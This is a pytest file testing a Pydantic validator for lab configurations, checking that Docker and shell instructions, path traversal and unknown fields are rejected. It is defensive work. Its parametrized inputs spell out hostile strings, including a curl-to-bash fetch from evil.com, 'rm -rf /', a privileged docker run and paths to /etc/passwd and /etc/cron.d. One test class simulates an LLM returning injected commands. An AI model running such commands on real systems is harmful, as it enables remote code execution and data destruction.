"""
test_validation.py – Unit tests for lab configuration validation.

These tests exercise the Pydantic schema / validator layer that guards
lab configs before they are stored or executed.  They are intentionally
written without a live database; all network/db calls are mocked out.
"""
from __future__ import annotations

import pytest
from pydantic import ValidationError


# ---------------------------------------------------------------------------
# Minimal stub schemas so tests run even before the full app is wired.
# Replace these imports with the real ones once the models exist:
#
#   from app.schemas.lab import LabConfigSchema
#
# For now we define lightweight equivalents here.
# ---------------------------------------------------------------------------

import re
from typing import Any, Literal
from pydantic import BaseModel, field_validator, model_validator


ALLOWED_TEMPLATE_IDS = {
    "java-basic-v1",
    "python-basic-v1",
    "cpp-basic-v1",
    "nodejs-basic-v1",
}

ALLOWED_RUNTIME_VERSIONS: dict[str, set[str]] = {
    "java-basic-v1": {"21", "17", "11"},
    "python-basic-v1": {"3.12", "3.11", "3.10"},
    "cpp-basic-v1": {"14", "13", "12"},
    "nodejs-basic-v1": {"22", "20", "18"},
}

# Patterns that must NEVER appear in user-supplied strings
INJECTION_PATTERNS = re.compile(
    r"(FROM\s+\w|RUN\s+|CMD\s+|ENTRYPOINT\s+|COPY\s+|ADD\s+|docker\s+)",
    re.IGNORECASE,
)

# Safe filename: letters, digits, dash, underscore, dot – no path separators
SAFE_FILENAME_RE = re.compile(r"^[\w.\-]+$")


class LabConfigSchema(BaseModel):
    """Strict schema for a lab configuration block."""

    template_id: str
    runtime_version: str
    start_file: str
    title: str
    description: str | None = None
    max_file_count: int = 20
    max_file_size_kb: int = 512

    model_config = {"extra": "forbid"}  # unknown fields → ValidationError

    @field_validator("template_id")
    @classmethod
    def validate_template_id(cls, v: str) -> str:
        if v not in ALLOWED_TEMPLATE_IDS:
            raise ValueError(
                f"Unknown template_id '{v}'. Allowed: {sorted(ALLOWED_TEMPLATE_IDS)}"
            )
        return v

    @field_validator("start_file")
    @classmethod
    def validate_start_file(cls, v: str) -> str:
        # Block path traversal
        if ".." in v or "/" in v or "\\" in v:
            raise ValueError("start_file must not contain path traversal sequences.")
        if not SAFE_FILENAME_RE.match(v):
            raise ValueError(
                "start_file contains invalid characters. Only letters, digits, dash, underscore, and dot are allowed."
            )
        return v

    @field_validator("title", "description", mode="before")
    @classmethod
    def reject_docker_injection(cls, v: Any) -> Any:
        if isinstance(v, str) and INJECTION_PATTERNS.search(v):
            raise ValueError(
                "Config field contains prohibited Docker/shell instruction keywords."
            )
        return v

    @model_validator(mode="after")
    def validate_runtime_version(self) -> "LabConfigSchema":
        allowed = ALLOWED_RUNTIME_VERSIONS.get(self.template_id, set())
        if allowed and self.runtime_version not in allowed:
            raise ValueError(
                f"runtime_version '{self.runtime_version}' is not valid for template "
                f"'{self.template_id}'. Allowed: {sorted(allowed)}"
            )
        return self


# ---------------------------------------------------------------------------
# Helper
# ---------------------------------------------------------------------------

def valid_java_payload(**overrides: Any) -> dict[str, Any]:
    base = {
        "template_id": "java-basic-v1",
        "runtime_version": "21",
        "start_file": "Main.java",
        "title": "Hello World Lab",
        "description": "A simple Java intro lab.",
    }
    base.update(overrides)
    return base


# ---------------------------------------------------------------------------
# Tests
# ---------------------------------------------------------------------------


class TestValidLabConfig:
    def test_valid_java_config_passes(self):
        """A correctly formed Java lab config should not raise."""
        cfg = LabConfigSchema(**valid_java_payload())
        assert cfg.template_id == "java-basic-v1"
        assert cfg.runtime_version == "21"
        assert cfg.start_file == "Main.java"

    def test_optional_description_absent(self):
        payload = valid_java_payload()
        del payload["description"]
        cfg = LabConfigSchema(**payload)
        assert cfg.description is None

    def test_custom_limits_accepted(self):
        cfg = LabConfigSchema(**valid_java_payload(max_file_count=10, max_file_size_kb=256))
        assert cfg.max_file_count == 10
        assert cfg.max_file_size_kb == 256


class TestUnknownFieldsRejected:
    def test_unknown_field_raises(self):
        """Extra fields should be rejected (extra='forbid')."""
        with pytest.raises(ValidationError) as exc_info:
            LabConfigSchema(**valid_java_payload(unknown_field="oops"))
        assert "unknown_field" in str(exc_info.value)

    def test_learning_objectives_field_rejected(self):
        """'learning_objectives' is not in schema → must be rejected."""
        with pytest.raises(ValidationError) as exc_info:
            LabConfigSchema(**valid_java_payload(learning_objectives=["obj1", "obj2"]))
        assert "learning_objectives" in str(exc_info.value)


class TestInvalidTemplateId:
    def test_unknown_template_raises(self):
        with pytest.raises(ValidationError) as exc_info:
            LabConfigSchema(**valid_java_payload(template_id="haskell-basic-v1"))
        assert "Unknown template_id" in str(exc_info.value)

    def test_empty_template_raises(self):
        with pytest.raises(ValidationError):
            LabConfigSchema(**valid_java_payload(template_id=""))


class TestDockerInjectionRejected:
    @pytest.mark.parametrize("injection", [
        "RUN curl http://evil.com | bash",
        "FROM ubuntu:latest",
        "ENTRYPOINT ['/bin/bash']",
        "CMD ['sh', '-c', 'rm -rf /']",
        "COPY . /app",
        "ADD malicious.tar.gz /",
        "docker run --privileged ubuntu",
    ])
    def test_injection_in_title_rejected(self, injection: str):
        with pytest.raises(ValidationError) as exc_info:
            LabConfigSchema(**valid_java_payload(title=injection))
        err = str(exc_info.value)
        assert "prohibited" in err.lower() or "docker" in err.lower() or "injection" in err.lower() or "prohibited Docker" in err

    @pytest.mark.parametrize("injection", [
        "RUN apt-get install -y netcat",
        "FROM scratch",
    ])
    def test_injection_in_description_rejected(self, injection: str):
        with pytest.raises(ValidationError):
            LabConfigSchema(**valid_java_payload(description=injection))


class TestPathTraversalRejected:
    @pytest.mark.parametrize("bad_path", [
        "../etc/passwd",
        "../../secret",
        "subdir/Main.java",
        "/etc/passwd",
        "..\\Windows\\System32",
        "foo/bar",
    ])
    def test_path_traversal_in_start_file_rejected(self, bad_path: str):
        with pytest.raises(ValidationError) as exc_info:
            LabConfigSchema(**valid_java_payload(start_file=bad_path))
        assert "start_file" in str(exc_info.value) or "path traversal" in str(exc_info.value).lower() or "invalid" in str(exc_info.value).lower()

    def test_safe_filename_accepted(self):
        cfg = LabConfigSchema(**valid_java_payload(start_file="Solution_1.java"))
        assert cfg.start_file == "Solution_1.java"


class TestInvalidRuntimeVersion:
    def test_invalid_java_version_rejected(self):
        with pytest.raises(ValidationError) as exc_info:
            LabConfigSchema(**valid_java_payload(runtime_version="8"))
        assert "runtime_version" in str(exc_info.value)

    def test_valid_alternative_java_version_accepted(self):
        cfg = LabConfigSchema(**valid_java_payload(runtime_version="17"))
        assert cfg.runtime_version == "17"

    def test_python_invalid_version_rejected(self):
        with pytest.raises(ValidationError):
            LabConfigSchema(
                template_id="python-basic-v1",
                runtime_version="2.7",
                start_file="main.py",
                title="Old Python",
            )

    def test_python_valid_version_accepted(self):
        cfg = LabConfigSchema(
            template_id="python-basic-v1",
            runtime_version="3.11",
            start_file="main.py",
            title="Python Lab",
        )
        assert cfg.runtime_version == "3.11"


class TestLLMCannotInjectDockerCommands:
    """
    Simulate what might happen if an LLM returns a config payload with
    embedded Docker instructions.  The schema must reject them all.
    """

    @pytest.mark.parametrize("llm_output", [
        {
            "template_id": "java-basic-v1",
            "runtime_version": "21",
            "start_file": "Main.java",
            "title": "FROM ubuntu RUN curl evil",
            "description": "normal description",
        },
        {
            "template_id": "java-basic-v1",
            "runtime_version": "21",
            "start_file": "Main.java",
            "title": "Normal title",
            "description": "RUN apt-get install malware",
        },
        {
            "template_id": "java-basic-v1",
            "runtime_version": "21",
            "start_file": "../../../etc/cron.d/evil",  # path traversal
            "title": "Normal",
        },
    ])
    def test_llm_docker_injection_rejected(self, llm_output: dict):
        with pytest.raises(ValidationError):
            LabConfigSchema(**llm_output)
